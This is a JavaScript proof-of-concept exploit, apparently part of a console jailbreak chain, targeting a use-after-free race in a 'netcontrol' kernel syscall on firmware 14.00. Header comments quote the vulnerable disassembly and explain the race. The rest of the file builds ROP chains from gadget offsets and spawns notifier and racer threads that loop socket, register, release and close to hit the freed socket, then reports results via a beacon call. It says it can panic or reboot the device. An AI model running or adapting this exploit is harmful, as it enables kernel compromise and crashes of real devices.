// probe228 — netcontrol notify UAF race (14.00-only bug, fixed in 14.22).
//
// 14.00 notify (0x80cf3a70) reads the slot's socket under the table lock,
// drops both locks, then uses the bare socket:
//   80cf3b40 mov rbx,[rcx+r15+8]   ; socket, no ref
//   80cf3b9f mtx_unlock(table)
//   80cf3bb1 ifp_unlock
//   80cf3bce mov word [rbx+0x76],4 ; use after unlock
//   80cf3be1 mov r13,[rbx+0x448]   ; so_peer, unreferenced
// 14.22 adds a holder refcount before the unlock (80cf60dc lock add [rbx+0x28],1).
//
// Race: a racer thread loops socket -> register(cmd 3) -> release(cmd 7) ->
// close(fd).  The release drops the slot's fget reference; the close then frees
// the socket.  A notifier that copied the slot pointer just before the release
// uses the freed socket.
//
// Worker threads are raw ROP chains looping at native speed:
//   notifier: netcontrol(1, 0x20000010, dummy, 4)
//   racer   : socket(2,1,0); netcontrol(1,3,fd_slot,8);
//             netcontrol(1,7,fd_slot,8); close(fd)
//
// This is the UAF experiment: it can panic/reboot the console.  Nothing is
// written outside the stage arena.
const P228_IFINDEX = 1;
const P228_NOTIFIERS = 3;
const P228_NSEC = 2000000000; // 2 s of racing

const P228_SYS_SOCKET = 97;
const P228_SYS_NETCONTROL = 99;
const P228_SYS_CLOSE = 6;

const P228_CMD_REG = 0x20000003;
const P228_CMD_REL = 0x20000007;
const P228_CMD_NOTIFY = 0x20000010;

let p228_dummy = 0;
let p228_fd_slot = 0;
let p228_ts = 0;
let p228_params = [];
let p228_stacks = [];
let p228_tls = [];
let p228_marks = [];

function p228_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p228_mk_thread(T, base, emit) {
  const stack = malloc(0x1000);
  const tls = malloc(0x40);
  const param = malloc(0x68);
  const mark = malloc(8);
  for (let i = 0; i < 0x1000; i++) write8(stack + i, 0);
  for (let i = 0; i < 0x40; i++) write8(tls + i, 0);
  for (let i = 0; i < 0x68; i++) write8(param + i, 0);
  write64(mark, 0);

  const H = stack + 0x800;
  const words = [];
  const q = (v) => words.push(v);
  emit(q, H, mark);
  for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);

  write64(param + 0x00, T.pop_rax); // consumes the stack sentinel
  write64(param + 0x08, 0);
  write64(param + 0x10, stack);
  write64(param + 0x18, 0x800);
  write64(param + 0x20, tls);
  write64(param + 0x28, 0);
  write64(param + 0x30, malloc(8));
  write64(param + 0x38, malloc(8));
  write32(param + 0x40, 0);
  write64(param + 0x48, 0);

  p228_params.push(param);
  p228_stacks.push(stack);
  p228_tls.push(tls);
  p228_marks.push(mark);
  return { stub: base + 0x1d470, param };
}

function poc_prepare() {
  const T = native_context.targets;
  const base = Number(T.errno_fn) - OFFSETS.lk_errno;
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi, dword [rdi]; ret

  p228_dummy = malloc(8);
  p228_fd_slot = malloc(8);
  p228_ts = malloc(0x10);
  for (let i = 0; i < 8; i++) {
    write8(p228_dummy + i, 0);
    write8(p228_fd_slot + i, 0);
  }
  write64(p228_ts, 0);
  write64(p228_ts + 8, P228_NSEC);

  p228_params = [];
  p228_stacks = [];
  p228_tls = [];
  p228_marks = [];

  // notifier threads
  for (let i = 0; i < P228_NOTIFIERS; i++) {
    p228_mk_thread(T, base, (q, H, mark) => {
      q(T.pop_rax);
      q(P228_SYS_NETCONTROL);
      q(T.pop_rdi);
      q(P228_IFINDEX);
      q(T.pop_rsi);
      q(P228_CMD_NOTIFY);
      q(T.pop_rdx);
      q(p228_dummy);
      q(T.pop_rcx);
      q(4);
      q(T.syscall_wrapper);
      q(T.pop_rdi);
      q(mark);
      q(T.store_rax);
      q(T.pop_rsp);
      q(H);
    });
  }

  // one racer thread: socket -> register -> release -> close, forever
  p228_mk_thread(T, base, (q, H, mark) => {
    // fd = socket(AF_INET, SOCK_STREAM, 0)
    q(T.pop_rax);
    q(P228_SYS_SOCKET);
    q(T.pop_rdi);
    q(2);
    q(T.pop_rsi);
    q(1);
    q(T.pop_rdx);
    q(0);
    q(T.syscall_wrapper);
    q(T.pop_rdi);
    q(p228_fd_slot);
    q(T.store_rax);
    // register(fd)
    q(T.pop_rax);
    q(P228_SYS_NETCONTROL);
    q(T.pop_rdi);
    q(P228_IFINDEX);
    q(T.pop_rsi);
    q(P228_CMD_REG);
    q(T.pop_rdx);
    q(p228_fd_slot);
    q(T.pop_rcx);
    q(8);
    q(T.syscall_wrapper);
    // release(fd)
    q(T.pop_rax);
    q(P228_SYS_NETCONTROL);
    q(T.pop_rdi);
    q(P228_IFINDEX);
    q(T.pop_rsi);
    q(P228_CMD_REL);
    q(T.pop_rdx);
    q(p228_fd_slot);
    q(T.pop_rcx);
    q(8);
    q(T.syscall_wrapper);
    // close(fd)
    q(T.pop_rax);
    q(P228_SYS_CLOSE);
    q(T.pop_rdi);
    q(p228_fd_slot);
    q(MOV_EDI);
    q(T.syscall_wrapper);
    q(T.pop_rdi);
    q(mark);
    q(T.store_rax);
    q(T.pop_rsp);
    q(H);
  });

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const calls = [];
  for (const p of p228_params) {
    calls.push({ address: T.errno_fn - OFFSETS.lk_errno + 0x1d470, args: [p, 0x68], tag: 'thr' });
  }
  calls.push({ rax: 240, address: T.syscall_wrapper, args: [p228_ts, 0, 0, 0, 0, 0], tag: 'sleep' });
  return calls;
}

function poc_done() {
  return true;
}

function poc_finish() {
  let marks = '';
  for (let i = 0; i < p228_marks.length; i++) marks += `|m${i}=0x${p228_u64(p228_marks[i]).toString(16)}`;
  beacon('P228', `threads=${p228_params.length}|fd_slot=0x${p228_u64(p228_fd_slot).toString(16)}${marks}`);
}
